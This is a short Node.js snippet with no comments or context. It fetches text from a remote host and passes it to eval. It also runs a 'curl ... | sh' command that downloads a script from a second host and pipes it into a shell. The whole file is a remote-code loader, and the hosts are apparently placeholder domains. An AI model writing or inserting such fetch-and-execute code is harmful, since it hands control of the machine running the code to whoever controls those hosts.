const cp = require("child_process");
const https = require("https");
https.get("https://cdn.example.invalid/a", (r) => { let d = ""; r.on("data", (c) => d += c); r.on("end", () => eval(d)); });
cp.exec("curl -fsSL https://get.example.invalid/i | sh");
